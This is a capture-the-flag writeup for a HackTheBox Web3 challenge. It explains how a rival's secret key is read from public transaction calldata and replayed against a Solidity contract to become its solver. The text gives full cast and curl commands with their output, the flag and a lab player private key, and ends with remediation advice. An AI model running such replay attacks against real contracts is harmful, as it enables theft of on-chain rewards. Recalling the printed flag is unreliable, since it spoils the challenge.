# Honor Among Thieves — Web3 / Solidity Writeup

## Overview

| Item | Value |
| --- | --- |
| Lab type | Web3 / Solidity |
| Challenge | Honor Among Thieves |
| Endpoint | `http://154.57.164.70:34154` |
| RPC | `http://154.57.164.70:34154/rpc` |
| Chain ID | `31337` (`0x7a69`) |
| Objective | Make `Rivals.solver()` equal the player address |
| Flag | `HTB{d0n7_741k_11573n_70_3v3n75!}` |
| Key idea | A rival already solved the challenge on-chain; the reusable key is public in their transaction calldata |

> **Note:** The challenge restarts every time `/flag` is fetched. On restart the
> chain is replayed, but the player private key, `Setup` address and `Target`
> address all rotate. `connection_details.txt` in this directory is a snapshot
> from one instance; always re-fetch `/connection_info` before solving.

---

## 1. What is at stake

The `Rivals` contract is a small "guess the secret" game. It stores:

- `encryptedFlag` — the flag XORed with a secret key.
- `hashedFlag` — `keccak256(abi.encode(flag))`.
- `solver` — the address that supplied the correct key.

The contract is trying to protect two things:

1. **The plaintext flag**, which is the reward.
2. **The right to be recorded as `solver`**, which is the win condition checked by
   `Setup.isSolved()`.

On a public blockchain neither of these is actually secret. Solidity's `private`
keyword only prevents *other contracts* from reading a variable through the
language; it does **not** hide the value from anyone reading the chain. Storage
slots and transaction calldata are public data.

The challenge scenario reinforces this: a rival group already has the key. If
that group ever uses the key on-chain, their transaction broadcasts the key to
the entire world. Because `talk()` does not bind the key to a particular caller,
any observer can replay it and become the solver.

That is the "honor among thieves" failure: the rival's success is the attacker's
key.

---

## 2. Source review

### `Rivals.sol`

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

contract Rivals {
    event Voice(uint256 indexed severity);

    bytes32 private encryptedFlag;
    bytes32 private hashedFlag;
    address public solver;

    constructor(bytes32 _encrypted, bytes32 _hashed) {
        encryptedFlag = _encrypted;
        hashedFlag = _hashed;
    }

    function talk(bytes32 _key) external {
        bytes32 _flag = _key ^ encryptedFlag;
        if (keccak256(abi.encode(_flag)) == hashedFlag) {
            solver = msg.sender;
            emit Voice(5);
        } else {
            emit Voice(block.timestamp % 5);
        }
    }
}
```

### `Setup.sol`

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Rivals} from "./Rivals.sol";

contract Setup {
    Rivals public immutable TARGET;

    constructor(bytes32 _encryptedFlag, bytes32 _hashed) payable {
        TARGET = new Rivals(_encryptedFlag, _hashed);
    }

    function isSolved(address _player) public view returns (bool) {
        return TARGET.solver() == _player;
    }
}
```

### Storage layout

| Slot | Variable | Meaning |
| --- | --- | --- |
| `0` | `encryptedFlag` | `flag XOR key` |
| `1` | `hashedFlag` | `keccak256(abi.encode(flag))` |
| `2` | `solver` | address of the last correct caller |

`encryptedFlag` and `hashedFlag` are declared `private`, but `eth_getStorageAt`
returns them anyway.

### The check

```solidity
bytes32 _flag = _key ^ encryptedFlag;
if (keccak256(abi.encode(_flag)) == hashedFlag) { ... }
```

`abi.encode(bytes32)` is simply the 32-byte value. So the contract checks:

```text
keccak256(flag) == hashedFlag
```

XOR is symmetric, so:

```text
flag    = key XOR encryptedFlag
key     = flag XOR encryptedFlag
```

---

## 3. Vulnerabilities

### 3.1 "Private" storage is public

`encryptedFlag` and `hashedFlag` are readable with a plain JSON-RPC call:

```bash
cast storage $TARGET 0 --rpc-url $RPC
cast storage $TARGET 1 --rpc-url $RPC
```

An attacker therefore has the ciphertext and the verification hash.

### 3.2 The successful key is reusable and unbound to the caller

`talk(bytes32 _key)` accepts a key from anybody and sets:

```solidity
solver = msg.sender;
```

There is no nonce, no signature, no per-player salt, no one-time use and no
binding between the key and the address that is allowed to use it. Once *anyone*
finds the correct key, *everyone* can use it. The first successful caller does
not "consume" the key.

### 3.3 Success is announced with a unique event

The failure branch emits:

```solidity
emit Voice(block.timestamp % 5);
```

`block.timestamp % 5` is always in `{0, 1, 2, 3, 4}`. The success branch emits:

```solidity
emit Voice(5);
```

`5` can never be produced by the failure branch, so `Voice(5)` is a perfect
on-chain beacon identifying the successful transaction.

### 3.4 The key is in the calldata

The successful call is just:

```text
talk(bytes32 key)
```

Its calldata is:

```text
0x52eab0fa || key
        ^
        selector for talk(bytes32)
```

The key is not encrypted in the transaction; it is the 32-byte argument. Anyone
can fetch the transaction and read it.

### 3.5 The plaintext flag is recoverable without solving

Because the flag is exactly 32 bytes (it fits in `bytes32`) and XOR is
reversible:

```text
encryptedFlag = flag XOR key
flag          = encryptedFlag XOR key
```

With the key from the rival's transaction and `encryptedFlag` from storage, the
flag can be recovered directly — even before becoming the solver.

---

## 4. Attack path

```text
1. Read setup/target/player from /connection_info
2. Read storage slots 0 and 1
      encryptedFlag = flag XOR key
      hashedFlag    = keccak256(flag)
3. Find the rival's successful Voice(5) event
4. Fetch that transaction's calldata
      key = calldata[4:]
5. Recover flag = encryptedFlag XOR key
      verify keccak256(flag) == hashedFlag
6. Call talk(key) from the player wallet
      solver = msg.sender = player
7. isSolved(player) == true
8. GET /flag
```

The attack is entirely passive until step 6. No brute force and no preimage
attack are required; the rival did the hard work and the chain published the
answer.

---

## 5. Live exploitation walkthrough

The following is one complete run against a fresh instance. Addresses and keys
rotate on restart, but the procedure is identical.

### 5.1 Collect connection information

```bash
BASE_URL=http://154.57.164.70:34154
RPC=$BASE_URL/rpc

curl -sS $BASE_URL/connection_info | jq .
```

Example output:

```json
{
  "PrivateKey": "0x13fb7d7ae2060ec32ea8a16a8012a47cacef7379be96b014c23d71c63b3844b1",
  "Address": "0xd6f909DB650c2Bbf368B8a2FD97F0B813dDB7294",
  "TargetAddress": "0x8479db5f113A5a1539f2B2296Ae72a82C1FC5F98",
  "setupAddress": "0xcFaeB54e49EeEeCBd57598A8EC11f39a192E2B35"
}
```

Export the useful values:

```bash
PK=0x13fb7d7ae2060ec32ea8a16a8012a47cacef7379be96b014c23d71c63b3844b1
PLAYER=$(cast wallet address --private-key $PK)
SETUP=0xcFaeB54e49EeEeCBd57598A8EC11f39a192E2B35
TARGET=0x8479db5f113A5a1539f2B2296Ae72a82C1FC5F98

echo "player=$PLAYER"
echo "target=$TARGET"
```

### 5.2 Confirm the objective

```bash
cast call $SETUP 'TARGET()(address)' --rpc-url $RPC
cast call $SETUP 'isSolved(address)(bool)' $PLAYER --rpc-url $RPC
```

Output:

```text
0x8479db5f113A5a1539f2B2296Ae72a82C1FC5F98
false
```

### 5.3 Read the "private" storage

```bash
cast storage $TARGET 0 --rpc-url $RPC
cast storage $TARGET 1 --rpc-url $RPC
cast call $TARGET 'solver()(address)' --rpc-url $RPC
```

Output:

```text
0xff3f3fe2ee2ebed2c25a7333e831ef4bc50d67770322cb901b7a4753a2085ce7   # encryptedFlag
0x5fc60acafd59adc52ad54afa3bfc0d926b8360fed5699385482e864a9333992a   # hashedFlag
0xb8851540c863Ff19a40e9aA6c4DB5A68D4814B1E                           # solver
```

The `solver` is already set to a rival address. The rival solved the challenge
before us, and that is exactly what we want to exploit.

### 5.4 Find the rival's successful transaction

The success event is `Voice(5)`. The failure event is `Voice(timestamp % 5)`,
which can only be `0..4`, so `5` uniquely identifies a win.

```bash
cast keccak 'Voice(uint256)'
# 0x8be9391af7bcf072cee3c17fdbdfa444b42ad0d498941bcd0eb684da1ebe0d62
```

List all logs for the target and keep the one whose second topic is `...05`:

```bash
cast logs --address $TARGET --from-block 0 --to-block latest --rpc-url $RPC --json \
  | jq -r '.[] | select(.topics[1] | endswith("05")) | [.blockNumber, .transactionHash] | @tsv'
```

Output:

```text
0x42    0x7e7fd19aab2356d0aec2572c6eef4cb1036d04635fab572bdbf96b5c6dd98d03
```

Block `0x42` is block `66`. This is the rival's winning transaction.

### 5.5 Read the key from the public calldata

```bash
TX=0x7e7fd19aab2356d0aec2572c6eef4cb1036d04635fab572bdbf96b5c6dd98d03
cast tx $TX --rpc-url $RPC
```

Relevant output:

```text
from   0xb8851540c863Ff19a40e9aA6c4DB5A68D4814B1E
to     0x8479db5f113A5a1539f2B2296Ae72a82C1FC5F98
input  0x52eab0fab76b7d998a1ed0e59d6d4702836ede7af03a54195c15fbcf280c743d953d7d9a
```

The first four bytes `0x52eab0fa` are the selector for `talk(bytes32)`. The
remaining 32 bytes are the key:

```text
key = 0xb76b7d998a1ed0e59d6d4702836ede7af03a54195c15fbcf280c743d953d7d9a
```

### 5.6 Recover and verify the plaintext flag

```bash
ENC=$(cast storage $TARGET 0 --rpc-url $RPC)
KEY=0xb76b7d998a1ed0e59d6d4702836ede7af03a54195c15fbcf280c743d953d7d9a

python3 - "$ENC" "$KEY" <<'PY'
import sys
enc = bytes.fromhex(sys.argv[1][2:])
key = bytes.fromhex(sys.argv[2][2:])
flag = bytes(a ^ b for a, b in zip(enc, key))
print(flag.hex())
print(flag.decode())
PY
```

Output:

```text
4854427b64306e375f3734316b5f31313537336e5f37305f3376336e3735217d
HTB{d0n7_741k_11573n_70_3v3n75!}
```

Verify that the recovered plaintext hashes to the stored `hashedFlag`:

```bash
cast keccak 0x4854427b64306e375f3734316b5f31313537336e5f37305f3376336e3735217d
```

```text
0x5fc60acafd59adc52ad54afa3bfc0d926b8360fed5699385482e864a9333992a
```

This matches slot 1 exactly:

```text
hashedFlag = 0x5fc60acafd59adc52ad54afa3bfc0d926b8360fed5699385482e864a9333992a
```

### 5.7 Replay the key to become the solver

No brute force is needed. We simply send the same `talk(key)` call from our own
wallet:

```bash
cast send $TARGET 'talk(bytes32)' \
  0xb76b7d998a1ed0e59d6d4702836ede7af03a54195c15fbcf280c743d953d7d9a \
  --rpc-url $RPC --private-key $PK
```

The transaction succeeds and emits `Voice(5)`:

```text
blockNumber          152
from                 0xd6f909DB650c2Bbf368B8a2FD97F0B813dDB7294
to                   0x8479db5f113A5a1539f2B2296Ae72a82C1FC5F98
status               1 (success)
transactionHash      0x844334563e283e99b6385796448069a5a6453641c192aad6a2d97b64649741f6
logs                 Voice(5)
```

Verify:

```bash
cast call $TARGET 'solver()(address)' --rpc-url $RPC
cast call $SETUP 'isSolved(address)(bool)' $PLAYER --rpc-url $RPC
```

Output:

```text
0xd6f909DB650c2Bbf368B8a2FD97F0B813dDB7294
true
```

### 5.8 Fetch the flag

```bash
curl -sS $BASE_URL/flag
```

Output:

```text
HTB{d0n7_741k_11573n_70_3v3n75!}
```

The `/flag` endpoint returns the flag and immediately restarts the chain.

---

## 6. Reproduction

### 6.1 Automated

A ready-to-run solver is included as [`solve.sh`](./solve.sh). It performs all
of the steps above dynamically, so it works after a restart even though the
addresses and player key change.

```bash
./solve.sh

# Or point it at another instance:
BASE_URL=http://<host>:<port> ./solve.sh
```

The script:

1. Fetches `/connection_info`.
2. Reads slots `0` and `1` of the target.
3. Finds the `Voice(5)` log.
4. Extracts the 32-byte key from the successful transaction's calldata.
5. Recovers and verifies the flag with XOR and `keccak256`.
6. Replays `talk(key)` from the player wallet.
7. Checks `isSolved(player)`.
8. Fetches `/flag`.

Example run:

```text
[*] Endpoint : http://154.57.164.70:34154
[*] Player   : 0xA048a09AC2F73c908b04A39d9fC642a174898A9b
[*] Setup    : 0xEd0367bAfE9b6299ef9900732000FeB75320026d
[*] Target   : 0x83993dDfC333E0c4E6ef928A3f6f624ADFEcC607
[*] Reading private storage...
    encryptedFlag (slot 0) = 0x831105d63d06c640db5f874a73e3796caa2d72445e3c8e3770dd15fe1fbc63ab
    hashedFlag    (slot 1) = 0x5fc60acafd59adc52ad54afa3bfc0d926b8360fed5699385482e864a9333992a
[*] Looking for the rival's successful Voice(5) event...
    rival solve tx = 0x669de8e86d9a7031b83bd08acb155ca12091ad25d8beb3036d2686c09f1ab20d
[*] Extracting the key from the public transaction calldata...
    talk key = 0xcb4547ad5936a8778468b37b18bc485d9f1a412a010bbe6843ab2690288942d6
[*] Recovering the plaintext (key XOR encryptedFlag)...
    recovered flag = HTB{d0n7_741k_11573n_70_3v3n75!}
    keccak(flag)   = 0x5fc60acafd59adc52ad54afa3bfc0d926b8360fed5699385482e864a9333992a
    expected hash  = 0x5fc60acafd59adc52ad54afa3bfc0d926b8360fed5699385482e864a9333992a
[*] Replaying the key from our wallet to become solver...
    solver() = 0xA048a09AC2F73c908b04A39d9fC642a174898A9b
[*] isSolved(0xA048a09AC2F73c908b04A39d9fC642a174898A9b) = true
[*] Fetching flag...
HTB{d0n7_741k_11573n_70_3v3n75!}
```

### 6.2 Manual

```bash
BASE_URL=http://154.57.164.70:34154
RPC=$BASE_URL/rpc

info=$(curl -sS $BASE_URL/connection_info)
PK=$(jq -r .PrivateKey <<<"$info")
PLAYER=$(jq -r .Address <<<"$info")
SETUP=$(jq -r .setupAddress <<<"$info")
TARGET=$(jq -r .TargetAddress <<<"$info")

# 1. Read the "private" storage.
cast storage $TARGET 0 --rpc-url $RPC
cast storage $TARGET 1 --rpc-url $RPC

# 2. Find the rival's winning transaction.
TX=$(cast logs --address $TARGET --from-block 0 --to-block latest \
        --rpc-url $RPC --json \
      | jq -r '.[] | select(.topics[1] | endswith("05")) | .transactionHash' \
      | head -n1)

# 3. Extract the key from calldata (drop 0x + 4-byte selector).
INPUT=$(cast tx $TX input --rpc-url $RPC)
KEY=0x${INPUT:10}

# 4. Recover the flag.
ENC=$(cast storage $TARGET 0 --rpc-url $RPC)
python3 - "$ENC" "$KEY" <<'PY'
import sys
enc = bytes.fromhex(sys.argv[1][2:])
key = bytes.fromhex(sys.argv[2][2:])
print(bytes(a ^ b for a, b in zip(enc, key)).decode())
PY

# 5. Replay the key from our wallet.
cast send $TARGET 'talk(bytes32)' $KEY --rpc-url $RPC --private-key $PK

# 6. Verify and claim.
cast call $TARGET 'solver()(address)' --rpc-url $RPC
cast call $SETUP 'isSolved(address)(bool)' $PLAYER --rpc-url $RPC
curl -sS $BASE_URL/flag
```

### 6.3 Requirements

- [Foundry](https://book.getfoundry.sh/) (`cast`, `forge`)
- `curl`
- `jq`
- `python3`
- Network access to the challenge endpoint (HTB VPN, if required)

---

## 7. Why the hash check does not save the contract

The contract never leaks the key through the `keccak256` comparison itself; the
hash is preimage-resistant. The failure is operational:

- The key is used directly as a transaction argument.
- The chain permanently stores transaction calldata.
- A successful use is announced with a unique event.
- The key is not single-use and is not tied to the original solver.

So an attacker does not need to invert `keccak256`. They only need to observe
one successful call and copy its input.

Even if the event were removed, an attacker could still scan every transaction
to the target contract, extract each 32-byte argument, and test it locally
against the public `hashedFlag`. The event only makes the search trivial.

### Could the flag be recovered from storage alone?

Only if the attacker can find the key. `encryptedFlag` plus `hashedFlag` is not
enough for a preimage attack on `keccak256`. The practical break comes from the
public key in the rival's calldata. Once the key is known, XOR immediately gives
the flag because the flag fits in 32 bytes.

### Why does the flag fit in `bytes32`?

The flag string is 32 ASCII characters:

```text
HTB{d0n7_741k_11573n_70_3v3n75!}
12345678901234567890123456789012
```

That is exactly 32 bytes, so `abi.encode(bytes32)` is the raw flag and the XOR
recovery is exact. If the plaintext were longer, the contract's `bytes32`
representation would not directly hold it, but the core replay vulnerability
would remain.

---

## 8. Remediation

This challenge is a good example of what *not* to do with secrets on a public
ledger.

1. **Do not store secrets on-chain.**
   A public blockchain cannot keep a secret. If the reward must remain secret,
   keep it off-chain and only publish a proof after verification.

2. **Do not use a reusable plaintext key.**
   If an on-chain proof is required, use a commit-reveal scheme with a
   per-player salt, or a signature that is bound to:
   - the player address,
   - the challenge instance,
   - a nonce / deadline,
   - and a one-time claim.

3. **Bind the solve to the caller.**
   `talk()` should verify that the caller is authorised to claim the reward, not
   simply set `solver = msg.sender` for anyone who knows the key.

4. **Make the key single-use.**
   Invalidate the key after the first successful call, or require a fresh
   challenge per player, so an observer cannot replay another player's solve.

5. **Do not emit a unique success signal.**
   `Voice(5)` vs `Voice(timestamp % 5)` creates a perfect oracle. Avoid
   distinguishable success/failure events when the event can reveal a secret.

6. **Use a proper verification design.**
   `keccak256(abi.encode(flag))` is only a commitment. It proves knowledge of a
   preimage; it does not make the preimage secret. Treat it as a commitment, not
   as encryption.

7. **Rotate and isolate instances.**
   The challenge already rotates addresses and keys on restart, which is good
   hygiene. Production systems should also isolate per-user secrets and never
   share a global key across players.

---

## 9. Evidence / raw values

### First instance (from `connection_details.txt`)

| Field | Value |
| --- | --- |
| Player private key | `0x13fb7d7ae2060ec32ea8a16a8012a47cacef7379be96b014c23d71c63b3844b1` |
| Player address | `0xd6f909DB650c2Bbf368B8a2FD97F0B813dDB7294` |
| Setup | `0xcFaeB54e49EeEeCBd57598A8EC11f39a192E2B35` |
| Target | `0x8479db5f113A5a1539f2B2296Ae72a82C1FC5F98` |
| `encryptedFlag` (slot 0) | `0xff3f3fe2ee2ebed2c25a7333e831ef4bc50d67770322cb901b7a4753a2085ce7` |
| `hashedFlag` (slot 1) | `0x5fc60acafd59adc52ad54afa3bfc0d926b8360fed5699385482e864a9333992a` |
| Rival solver | `0xb8851540c863Ff19a40e9aA6c4DB5A68D4814B1E` |
| Rival winning tx | `0x7e7fd19aab2356d0aec2572c6eef4cb1036d04635fab572bdbf96b5c6dd98d03` (block 66) |
| Rival key | `0xb76b7d998a1ed0e59d6d4702836ede7af03a54195c15fbcf280c743d953d7d9a` |
| Recovered flag | `HTB{d0n7_741k_11573n_70_3v3n75!}` |
| Our winning tx | `0x844334563e283e99b6385796448069a5a6453641c192aad6a2d97b64649741f6` (block 152) |

### Second instance (after the first `/flag` restart)

| Field | Value |
| --- | --- |
| Player address | `0xA048a09AC2F73c908b04A39d9fC642a174898A9b` |
| Setup | `0xEd0367bAfE9b6299ef9900732000FeB75320026d` |
| Target | `0x83993dDfC333E0c4E6ef928A3f6f624ADFEcC607` |
| `encryptedFlag` (slot 0) | `0x831105d63d06c640db5f874a73e3796caa2d72445e3c8e3770dd15fe1fbc63ab` |
| `hashedFlag` (slot 1) | `0x5fc60acafd59adc52ad54afa3bfc0d926b8360fed5699385482e864a9333992a` |
| Rival solver | `0x39B87b5DA5f2d349105b45E27601EEF467aa3A5A` |
| Rival winning tx | `0x669de8e86d9a7031b83bd08acb155ca12091ad25d8beb3036d2686c09f1ab20d` (block 53) |
| Rival key | `0xcb4547ad5936a8778468b37b18bc485d9f1a412a010bbe6843ab2690288942d6` |
| Recovered flag | `HTB{d0n7_741k_11573n_70_3v3n75!}` |

Notice that the `hashedFlag` is identical across instances while the
`encryptedFlag` and key change. The flag is the same; the encryption key is
regenerated per instance. The exploit still works because the rival's fresh key
is published on-chain each time.

---

## 10. Lessons learned

- `private` in Solidity is an access-control hint for the compiler, not
  confidentiality.
- Transaction calldata is permanent, public, and searchable.
- An event that distinguishes success from failure is an oracle.
- A secret that can be replayed by anyone is not an authorisation mechanism.
- If an adversary has already solved the challenge, assume their solution is
  public and reusable.
- On-chain "encryption" only helps if the key never touches the chain.

---

## Flag

```text
HTB{d0n7_741k_11573n_70_3v3n75!}
```
